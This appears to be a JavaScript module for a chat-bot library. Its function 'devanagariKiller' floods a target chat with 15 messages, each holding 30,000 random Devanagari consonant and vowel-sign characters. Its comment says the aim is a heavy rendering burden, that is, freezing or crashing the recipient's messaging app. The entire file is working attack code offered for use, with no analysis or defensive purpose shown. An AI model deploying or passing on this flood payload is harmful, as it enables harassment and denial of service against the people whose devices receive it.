// devanagariKiller - consonant + vowel-sign pairs, huge conjunct burden
const c = ['\u0915','\u0916','\u0917','\u0918','\u0919'], v = ['\u093E','\u093F','\u0940','\u0941','\u0942','\u0943','\u0944'];
const pick = a => a[Math.floor(Math.random() * a.length)];
module.exports = async function devanagariKiller(sock, jid, n = 15) {
  let sent = 0;
  for (let i = 0; i < n; i++) {
    let s = ''; for (let k = 0; k < 15000; k++) s += pick(c) + pick(v);
    try { await sock.sendMessage(jid, { text: s }); sent++; } catch {}
  }
  return { sent };
};
